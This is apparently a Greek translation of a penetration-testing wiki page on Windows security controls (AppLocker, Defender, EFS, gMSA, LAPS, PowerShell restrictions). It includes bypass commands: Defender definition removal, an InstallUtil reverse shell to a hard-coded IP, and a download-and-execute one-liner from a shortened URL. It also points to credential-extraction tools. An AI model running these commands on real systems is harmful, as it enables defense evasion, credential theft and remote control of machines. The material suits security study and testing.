# <span class="translation-source-anchor" id="windows-security-controls"></span>Μηχανισμοί ασφαλείας των Windows

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Πολιτική AppLocker

Η λίστα επιτρεπόμενων εφαρμογών είναι ένας κατάλογος εγκεκριμένων εφαρμογών λογισμικού ή εκτελέσιμων αρχείων που επιτρέπεται να υπάρχουν και να εκτελούνται σε ένα σύστημα. Στόχος είναι η προστασία του περιβάλλοντος από επιβλαβές κακόβουλο λογισμικό και μη εγκεκριμένο λογισμικό που δεν ανταποκρίνεται στις συγκεκριμένες επιχειρηματικές ανάγκες ενός οργανισμού.

Το [AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) είναι η **λύση της Microsoft για τη δημιουργία λίστας επιτρεπόμενων εφαρμογών** και παρέχει στους διαχειριστές συστημάτων έλεγχο σχετικά με το στους διαχειριστές έλεγχο ως προς το **ποιες εφαρμογές και ποια αρχεία μπορούν να εκτελούν οι χρήστες**. Παρέχει **λεπτομερή έλεγχο** των εκτελέσιμων αρχείων, των σεναρίων, των αρχείων εγκατάστασης των Windows, των DLL, των πακεταρισμένων εφαρμογών και των προγραμμάτων εγκατάστασης πακεταρισμένων εφαρμογών.\
Οι οργανισμοί συχνά **αποκλείουν τα cmd.exe και PowerShell.exe** και την πρόσβαση εγγραφής σε ορισμένους καταλόγους, **αλλά όλα αυτά μπορούν να παρακαμφθούν**.

### <span class="translation-source-anchor" id="check"></span>Έλεγχος

Έλεγχος των αρχείων/επεκτάσεων που βρίσκονται στη λίστα αποκλεισμού/επιτρεπόμενων:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

Το `Test-AppLockerPolicy` αξιολογεί υποψήφια αρχεία για μια συγκεκριμένη ταυτότητα βάσει μιας πολιτικής AppLocker. Δοκιμάστε τον λογαριασμό του οποίου το διακριτικό θα χρησιμοποιηθεί για την εκτέλεση του ωφέλιμου φορτίου, επειδή οι κανόνες μπορούν να αφορούν χρήστες ή ομάδες· το `Get-AppLockerFileInformation` είναι επίσης χρήσιμο για τον έλεγχο της διαδρομής, του κατακερματισμού και των μεταδεδομένων εκδότη, βάσει των οποίων μπορεί να εφαρμοστούν κανόνες.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Πριν θεωρήσετε ότι ένα αποτέλεσμα δοκιμής με άρνηση σημαίνει πως επιβάλλεται αποκλεισμός, ελέγξτε την **πραγματική λειτουργία επιβολής της συγκεκριμένης συλλογής κανόνων** και την υπηρεσία Ταυτότητας Εφαρμογών. Η `AuditOnly` αξιολογεί τους κανόνες, αλλά εξακολουθεί να επιτρέπει την εκτέλεση, ενώ η `NotConfigured` δεν ισοδυναμεί με απενεργοποίηση όταν η συγκεκριμένη συλλογή περιέχει κανόνες.<sup>[[7]](#references)</sup> Μια διακοπείσα υπηρεσία `AppIDSvc` εμποδίζει την επιβολή του AppLocker.<sup>[[9]](#references)</sup> Αυτοί οι έλεγχοι διακρίνουν μια πραγματική παράκαμψη από μια πολιτική που δεν απέκλεισε ποτέ το αρχείο.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

Για μια ελεγχόμενη δοκιμή εκτέλεσης, συγκρίνετε το αρχείο καταγραφής συμβάντων του AppLocker: τα **8003/8006** σημαίνουν ότι το EXE/DLL ή το σενάριο/MSI θα είχε αποκλειστεί σε λειτουργία ελέγχου· τα **8004/8007** σημαίνουν ότι πράγματι αποκλείστηκε. Δοκιμάστε τον ίδιο τύπο αρχείου και την ίδια ταυτότητα με την προβλεπόμενη διαδρομή εκτέλεσης.<sup>[[8]](#references)</sup>

Αυτή η διαδρομή μητρώου περιέχει τις ρυθμίσεις παραμέτρων και τις πολιτικές που εφαρμόζει το AppLocker, επιτρέποντας την επισκόπηση του τρέχοντος συνόλου κανόνων που επιβάλλονται στο σύστημα:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Παράκαμψη

- Χρήσιμοι **εγγράψιμοι φάκελοι** για την παράκαμψη της πολιτικής AppLocker: Αν το AppLocker επιτρέπει την εκτέλεση οτιδήποτε μέσα στο `C:\Windows\System32` ή στο `C:\Windows`, υπάρχουν **εγγράψιμοι φάκελοι** που μπορείτε να χρησιμοποιήσετε για να **παρακάμψετε αυτήν την πολιτική**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Τα κοινώς **έμπιστα** δυαδικά αρχεία [**«LOLBAS»**](https://lolbas-project.github.io/) μπορούν επίσης να φανούν χρήσιμα για την παράκαμψη του AppLocker.
- **Οι κακογραμμένοι κανόνες μπορούν επίσης να παρακαμφθούν**
  - Για παράδειγμα, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, μπορείτε να δημιουργήσετε έναν **φάκελο με όνομα `allowed`** οπουδήποτε και θα επιτρέπεται.
  - Οι οργανισμοί συχνά επικεντρώνονται επίσης στον **αποκλεισμό του εκτελέσιμου αρχείου `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, αλλά ξεχνούν τις **άλλες** [**θέσεις των εκτελέσιμων αρχείων PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), όπως το `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` ή το `PowerShell_ISE.exe`.
- Η **επιβολή περιορισμών στα DLL ενεργοποιείται πολύ σπάνια** , λόγω του πρόσθετου φόρτου που μπορεί να επιφέρει σε ένα σύστημα και των δοκιμών που απαιτούνται για να διασφαλιστεί ότι δεν θα προκληθούν προβλήματα. Επομένως, η χρήση **DLL ως κερκόπορτας θα βοηθήσει στην παράκαμψη του AppLocker**.
- Μπορείτε να χρησιμοποιήσετε το [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ή το [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) για να **εκτελέσετε κώδικα PowerShell** σε οποιαδήποτε διεργασία και να παρακάμψετε το AppLocker. Για περισσότερες πληροφορίες, δείτε: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Αποθήκευση διαπιστευτηρίων

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Διαχειριστής λογαριασμών ασφαλείας (SAM)

Τα τοπικά διαπιστευτήρια βρίσκονται σε αυτό το αρχείο· οι κωδικοί πρόσβασης είναι κατακερματισμένοι.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Τοπική αρχή ασφαλείας (LSA) – LSASS

Τα **διαπιστευτήρια** (σε κατακερματισμένη μορφή) **αποθηκεύονται** στη **μνήμη** αυτού του υποσυστήματος για σκοπούς ενιαίας σύνδεσης (Single Sign-On).\
Το **LSA** διαχειρίζεται την τοπική **πολιτική ασφαλείας** (πολιτική κωδικών πρόσβασης, δικαιώματα χρηστών...), τον **έλεγχο ταυτότητας**, τα **διακριτικά πρόσβασης**...\
Το LSA είναι αυτό που θα **ελέγξει** αν τα παρεχόμενα διαπιστευτήρια υπάρχουν στο αρχείο **SAM** (για τοπική σύνδεση) και θα **επικοινωνήσει** με τον **ελεγκτή τομέα** για να ελέγξει την ταυτότητα ενός χρήστη τομέα.

Τα **διαπιστευτήρια** **αποθηκεύονται** μέσα στη **διεργασία LSASS**: εισιτήρια Kerberos, κατακερματισμοί NT και LM, κωδικοί πρόσβασης που αποκρυπτογραφούνται εύκολα.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Μυστικά LSA

Το LSA μπορεί να αποθηκεύσει ορισμένα διαπιστευτήρια στον δίσκο:

- Κωδικός πρόσβασης του λογαριασμού υπολογιστή του Active Directory (μη προσβάσιμος ελεγκτής τομέα).
- Κωδικοί πρόσβασης λογαριασμών υπηρεσιών των Windows
- Κωδικοί πρόσβασης για προγραμματισμένες εργασίες
- Άλλα (κωδικός πρόσβασης εφαρμογών IIS...)

### NTDS.dit

Είναι η βάση δεδομένων του Active Directory. Υπάρχει μόνο στους ελεγκτές τομέα.

## Defender

Το [**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) είναι ένα antivirus που διατίθεται στα Windows 10 και Windows 11, καθώς και σε εκδόσεις του Windows Server. **Μπλοκάρει** κοινά εργαλεία δοκιμών διείσδυσης, όπως το **`WinPEAS`**. Ωστόσο, υπάρχουν τρόποι να **παρακαμφθούν αυτές οι προστασίες**.

### <span class="translation-source-anchor" id="check-1"></span>Έλεγχος

Για να ελέγξετε την **κατάσταση** του **Defender** , μπορείτε να εκτελέσετε το cmdlet PS **`Get-MpComputerStatus`** (ελέγξτε την τιμή του **`RealTimeProtectionEnabled`** για να διαπιστώσετε αν είναι ενεργό):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Για να το απαριθμήσετε, μπορείτε επίσης να εκτελέσετε:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Κρυπτογραφημένο σύστημα αρχείων (EFS)

Το EFS προστατεύει τα αρχεία μέσω κρυπτογράφησης, χρησιμοποιώντας ένα **συμμετρικό κλειδί** που ονομάζεται **Κλειδί κρυπτογράφησης αρχείου (FEK)**. Αυτό το κλειδί κρυπτογραφείται με το **δημόσιο κλειδί** του χρήστη και αποθηκεύεται στα μεταδεδομένα NTFS `$EFS` του αρχείου (`$LOGGED_UTILITY_STREAM`), **όχι** σε μια συνηθισμένη εναλλακτική ροή δεδομένων `$DATA`.<sup>[[10]](#references)</sup> Όταν απαιτείται αποκρυπτογράφηση, το αντίστοιχο **ιδιωτικό κλειδί** του ψηφιακού πιστοποιητικού του χρήστη αποκρυπτογραφεί το FEK. Ένας ρυθμισμένος παράγοντας ανάκτησης δεδομένων (DRA) διαθέτει ένα ξεχωριστό κρυπτογραφημένο αντίγραφο του FEK στο πεδίο ανάκτησης δεδομένων.<sup>[[13]](#references)</sup>

Οι **περιπτώσεις αποκρυπτογράφησης χωρίς ενέργεια του χρήστη** περιλαμβάνουν:

- Όταν αρχεία ή φάκελοι μετακινούνται σε σύστημα αρχείων που δεν υποστηρίζει EFS, όπως το [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), αποκρυπτογραφούνται αυτόματα.
- Τα κρυπτογραφημένα αρχεία που αποστέλλονται μέσω δικτύου με το πρωτόκολλο SMB/CIFS αποκρυπτογραφούνται πριν από τη μετάδοση.

Αυτή η μέθοδος κρυπτογράφησης επιτρέπει στον κάτοχο **διαφανή πρόσβαση** στα κρυπτογραφημένα αρχεία. Ωστόσο, η απλή αλλαγή του κωδικού πρόσβασης του κατόχου και η σύνδεση δεν επιτρέπουν την αποκρυπτογράφηση.

**Βασικά σημεία**:

- Το EFS χρησιμοποιεί ένα συμμετρικό FEK, το οποίο κρυπτογραφείται με το δημόσιο κλειδί του χρήστη.
- Για την αποκρυπτογράφηση χρησιμοποιείται το ιδιωτικό κλειδί του χρήστη, ώστε να αποκτηθεί πρόσβαση στο FEK.
- Η αυτόματη αποκρυπτογράφηση πραγματοποιείται υπό συγκεκριμένες συνθήκες, όπως κατά την αντιγραφή σε FAT32 ή τη μετάδοση μέσω δικτύου.
- Ο κάτοχος έχει πρόσβαση στα κρυπτογραφημένα αρχεία χωρίς επιπλέον βήματα.

### <span class="translation-source-anchor" id="check-efs-info"></span>Έλεγχος πληροφοριών EFS

Μην συμπεραίνετε ότι χρησιμοποιείται EFS από το `%APPDATA%\Microsoft\Protect`: αποθηκεύει κύρια κλειδιά DPAPI για πολλές λειτουργίες των Windows.<sup>[[19]](#references)</sup> Αντί γι' αυτό, εξετάστε ένα κρυπτογραφημένο αρχείο με την εντολή `cipher /c "C:\path\file"` για να δείτε τα πιστοποιητικά χρήστη και ανάκτησης. Οι εντολές `cipher /e` και `cipher /d` κρυπτογραφούν και αποκρυπτογραφούν αρχεία για μια οντότητα που διαθέτει το αντίστοιχο ιδιωτικό κλειδί.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Αποκρυπτογράφηση αρχείων EFS

Αν η εντολή `cipher /c` εμφανίζει ένα πιστοποιητικό ανάκτησης και διαθέτετε το **αντίστοιχο ιδιωτικό κλειδί DRA** σε αρχείο PFX, εισαγάγετε το PFX στο χώρο αποθήκευσης πιστοποιητικών του τρέχοντος χρήστη, και, στη συνέχεια, αποκρυπτογραφήστε το αρχείο.<sup>[[11]](#references)[[12]](#references)</sup> Ένα νέο πιστοποιητικό DRA δεν μπορεί να αποκρυπτογραφήσει παλαιότερα αρχεία: το δημόσιο κλειδί του πρέπει να είχε συμπεριληφθεί κατά την κρυπτογράφηση του αρχείου. Η πρόσβαση μέσω ACL του NTFS ή η απλή επαναφορά του κωδικού πρόσβασης ενός λογαριασμού δεν παρέχει το απαιτούμενο ιδιωτικό κλειδί.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Ως εξουσιοδοτημένο σύστημα

Αυτή η προσέγγιση απαιτεί από τον **χρήστη-θύμα** να **εκτελεί** μια **διεργασία** στον κεντρικό υπολογιστή. Αν ισχύει αυτό, από μια συνεδρία `meterpreter` μπορείτε να πλαστοπροσωπήσετε το διακριτικό διεργασίας του χρήστη (`impersonate_token` από το `incognito`). Εναλλακτικά, μπορείτε να `migrate` στη διεργασία του χρήστη.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Γνωρίζοντας τον κωδικό πρόσβασης του χρήστη

Το Mimikatz μπορεί να εισαγάγει το πιστοποιητικό και το ιδιωτικό κλειδί του χρήστη και στη συνέχεια να τα χρησιμοποιήσει για την αποκρυπτογράφηση αρχείων που προστατεύονται με EFS.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Λογαριασμοί υπηρεσίας ομάδας με διαχείριση (gMSA)

Η Microsoft ανέπτυξε τους **λογαριασμούς υπηρεσίας ομάδας με διαχείριση (gMSA)** για να απλοποιήσει τη διαχείριση λογαριασμών υπηρεσίας στις υποδομές IT. Σε αντίθεση με τους παραδοσιακούς λογαριασμούς υπηρεσίας, στους οποίους συχνά είναι ενεργοποιημένη η ρύθμιση «**Ο κωδικός πρόσβασης δεν λήγει ποτέ**», οι gMSA προσφέρουν μια ασφαλέστερη και πιο εύχρηστη λύση:

- **Αυτόματη διαχείριση κωδικών πρόσβασης**: Οι gMSA χρησιμοποιούν έναν σύνθετο κωδικό πρόσβασης 240 byte, ο οποίος συνήθως αλλάζει κάθε 30 ημέρες. Οι ελεγκτές τομέα τον παράγουν χρησιμοποιώντας υλικό κλειδιού KDS, καταργώντας την ανάγκη για μη αυτόματες ενημερώσεις κωδικών πρόσβασης.<sup>[[16]](#references)[[20]](#references)</sup>
- **Ενισχυμένη ασφάλεια**: Αυτοί οι λογαριασμοί δεν επηρεάζονται από κλειδώματα και δεν μπορούν να χρησιμοποιηθούν για διαδραστικές συνδέσεις, γεγονός που ενισχύει την ασφάλειά τους.
- **Υποστήριξη πολλών κεντρικών υπολογιστών**: Οι gMSA μπορούν να χρησιμοποιούνται από κοινού σε πολλούς κεντρικούς υπολογιστές, καθιστώντας τους ιδανικούς για υπηρεσίες που εκτελούνται σε πολλούς διακομιστές.
- **Δυνατότητα προγραμματισμένων εργασιών**: Σε αντίθεση με τους διαχειριζόμενους λογαριασμούς υπηρεσίας, οι gMSA υποστηρίζουν την εκτέλεση προγραμματισμένων εργασιών.
- **Απλοποιημένη διαχείριση SPN**: Το σύστημα ενημερώνει αυτόματα το Service Principal Name (SPN) όταν αλλάζουν τα στοιχεία sAMaccount ή το όνομα DNS του υπολογιστή, απλοποιώντας έτσι τη διαχείριση των SPN.

Ένας ελεγκτής τομέα δημιουργεί κατά την ανάγνωση το χαρακτηριστικό LDAP _**msDS-ManagedPassword**_ από υλικό κωδικού πρόσβασης που προέρχεται από το KDS· η τιμή δεν είναι ένας κωδικός πρόσβασης αποθηκευμένος ανεξάρτητα. Συνήθως αλλάζει κάθε 30 ημέρες.<sup>[[20]](#references)</sup> Το [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) που επιστρέφεται **δεν είναι κρυπτογραφημένος κωδικός πρόσβασης**: το πεδίο `CurrentPassword` περιέχει τον κωδικό πρόσβασης σε μορφή απλού κειμένου.<sup>[[14]](#references)</sup> Η πρόσβαση ελέγχεται με βάση το `msDS-GroupMSAMembership`, επομένως καλύπτεται κάθε principal στον οποίο έχουν παραχωρηθεί δικαιώματα ανάκτησης, όχι μόνο οι διαχειριστές ή οι κεντρικοί υπολογιστές της υπηρεσίας.<sup>[[15]](#references)</sup> Η σύνδεση LDAP πρέπει να διασφαλίζει την εμπιστευτικότητα, για παράδειγμα μέσω LDAPS ή σφράγισης SASL.<sup>[[20]](#references)</sup>

Για παραγωγή κωδικών πρόσβασης εκτός σύνδεσης μετά την έκθεση του ριζικού κλειδιού KDS, ανατρέξτε στο [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md).

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Μπορείτε να διαβάσετε αυτόν τον κωδικό πρόσβασης με το [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader):

```
/GMSAPasswordReader --AccountName jkohler
```

[**Βρείτε περισσότερες πληροφορίες σε αυτήν την ανάρτηση**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Επίσης, δείτε αυτήν την [ιστοσελίδα](https://cube0x0.github.io/Relaying-for-gMSA/) σχετικά με τον τρόπο εκτέλεσης μιας **επίθεσης αναμετάδοσης NTLM** για να **διαβάσετε** τον **κωδικό πρόσβασης** του **gMSA**.<sup>[[3]](#references)</sup>

## LAPS

Κατά την απαρίθμηση, διακρίνετε το **παλαιότερο Microsoft LAPS** από την εγγενή υλοποίηση **Windows LAPS** . Το Windows LAPS κυκλοφόρησε στις ενημερώσεις των Windows της 11ης Απριλίου 2023 και μπορεί να δημιουργεί αντίγραφο ασφαλείας ενός διαχειριζόμενου κωδικού πρόσβασης τοπικού διαχειριστή στο **Windows Server Active Directory** ή στο **Microsoft Entra ID**. Σε αναπτύξεις που βασίζονται στο AD, μπορεί επιπλέον να κρυπτογραφεί κωδικούς πρόσβασης, να διατηρεί ιστορικό κρυπτογραφημένων κωδικών πρόσβασης και να διαχειρίζεται τον κωδικό πρόσβασης DSRM ενός ελεγκτή τομέα. Το παλαιότερο MSI που διατίθεται για λήψη έχει καταργηθεί σε νεότερες εκδόσεις των Windows, αν και το Windows LAPS μπορεί να λειτουργεί σε λειτουργία εξομοίωσης παλαιότερης έκδοσης.<sup>[[6]](#references)</sup>

Επειδή το παλαιό Microsoft LAPS και το Windows LAPS είναι ξεχωριστές υλοποιήσεις, προσδιορίστε ποιο από τα δύο είναι εγκατεστημένο πριν εφαρμόσετε επιθέσεις που αφορούν συγκεκριμένα χαρακτηριστικά ή cmdlet. Η συνδεδεμένη σελίδα καλύπτει τον εντοπισμό, την απαρίθμηση ACL, την ανάκτηση, τη χειραγώγηση της λήξης και την ανάκτηση εκτός σύνδεσης, χωρίς να επαναλαμβάνει εδώ αυτές τις διαδικασίες.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Λειτουργία περιορισμένης γλώσσας PS

Η [**Λειτουργία περιορισμένης γλώσσας**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) του PowerShell **περιορίζει πολλές από τις δυνατότητες** που απαιτούνται για την αποτελεσματική χρήση του PowerShell, όπως τον αποκλεισμό αντικειμένων COM, την αποδοχή μόνο εγκεκριμένων τύπων .NET, τις ροές εργασιών που βασίζονται σε XAML, τις κλάσεις PowerShell και άλλα.

### <span class="translation-source-anchor" id="check-2"></span>**Έλεγχος**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Παράκαμψη

Το `powershell.exe -Version 2` αποτελούσε παλαιότερη υποβάθμιση έκδοσης μόνο σε υπολογιστές όπου ήταν εγκατεστημένη η προαιρετική μηχανή PowerShell 2. Δεν περιλαμβάνεται πλέον στις ενημερωμένες εκδόσεις Windows 11 24H2 ή Windows Server 2025· μην το θεωρείτε τρέχουσα παράκαμψη του CLM.<sup>[[17]](#references)</sup> Όταν εφαρμόζεται έλεγχος εφαρμογών, το PowerShell εκτελεί μη έμπιστο κώδικα σε λειτουργία περιορισμένης γλώσσας, ενώ τα σενάρια που εμπιστεύεται η πολιτική μπορούν να εκτελούνται σε λειτουργία πλήρους γλώσσας.<sup>[[18]](#references)</sup>

Για παλαιότερες διαμορφώσεις, μπορείτε να χρησιμοποιήσετε το [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Για τη μεταγλώττισή του, ίσως χρειαστεί** **να** _**προσθέσετε μια αναφορά**_ -> _Αναζήτηση_ ->_Αναζήτηση_ -> προσθέστε `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` και **αλλάξτε το έργο σε .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Άμεση παράκαμψη:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Αντίστροφο κέλυφος:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Μπορείτε να χρησιμοποιήσετε το [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ή το [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) για να **εκτελέσετε κώδικα Powershell** σε οποιαδήποτε διεργασία και να παρακάμψετε την περιορισμένη λειτουργία. Για περισσότερες πληροφορίες, δείτε: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Πολιτική εκτέλεσης PS

Από προεπιλογή, έχει οριστεί σε **περιορισμένη.** Οι κύριοι τρόποι παράκαμψης αυτής της πολιτικής:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Μπορείτε να βρείτε περισσότερα [εδώ](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Διεπαφή παρόχου υποστήριξης ασφάλειας (SSPI)

Είναι το API που μπορεί να χρησιμοποιηθεί για την πιστοποίηση της ταυτότητας χρηστών.

Η SSPI αναλαμβάνει να εντοπίσει το κατάλληλο πρωτόκολλο για δύο υπολογιστές που θέλουν να επικοινωνήσουν. Η προτιμώμενη μέθοδος είναι το Kerberos. Στη συνέχεια, η SSPI διαπραγματεύεται ποιο πρωτόκολλο πιστοποίησης ταυτότητας θα χρησιμοποιηθεί· αυτά τα πρωτόκολλα πιστοποίησης ταυτότητας ονομάζονται πάροχοι υποστήριξης ασφαλείας (SSP), βρίσκονται σε κάθε υπολογιστή Windows με τη μορφή DLL και οι δύο υπολογιστές πρέπει να υποστηρίζουν τον ίδιο πάροχο για να μπορούν να επικοινωνήσουν.

### <span class="translation-source-anchor" id="main-ssps"></span>Κύριοι SSP

- **Kerberos**: Η προτιμώμενη επιλογή
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** και **NTLMv2**: Για λόγους συμβατότητας
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Διακομιστές ιστού και LDAP, ο κωδικός πρόσβασης σε μορφή κατακερματισμού MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL και TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Χρησιμοποιείται για τη διαπραγμάτευση του πρωτοκόλλου που θα χρησιμοποιηθεί (Kerberos ή NTLM, με προεπιλογή το Kerberos)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Η διαπραγμάτευση μπορεί να προτείνει πολλές μεθόδους ή μόνο μία.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Έλεγχος λογαριασμού χρήστη

Ο [Έλεγχος λογαριασμού χρήστη (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) είναι μια δυνατότητα που ενεργοποιεί μια **προτροπή συγκατάθεσης για ενέργειες με αυξημένα δικαιώματα**.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Παράκαμψη του AppLocker και της λειτουργίας περιορισμένης γλώσσας του PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [οδηγός ~ αποκρυπτογράφηση αρχείων EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [Αναμετάδοση για gMSA](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [15 τρόποι παράκαμψης της πολιτικής εκτέλεσης του PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [Χρήση των cmdlet του Windows PowerShell για το AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Επισκόπηση του Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [Εργασία με κανόνες του AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [Χρήση της Προβολής συμβάντων με το AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [Διεργασίες και αλληλεπιδράσεις του AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Ροές αρχείων (τοπικά συστήματα αρχείων)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Εντολή Cipher](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Εντολή Certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Δημιουργία αντιγράφου ασφαλείας του ιδιωτικού κλειδιού του παράγοντα ανάκτησης EFS](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
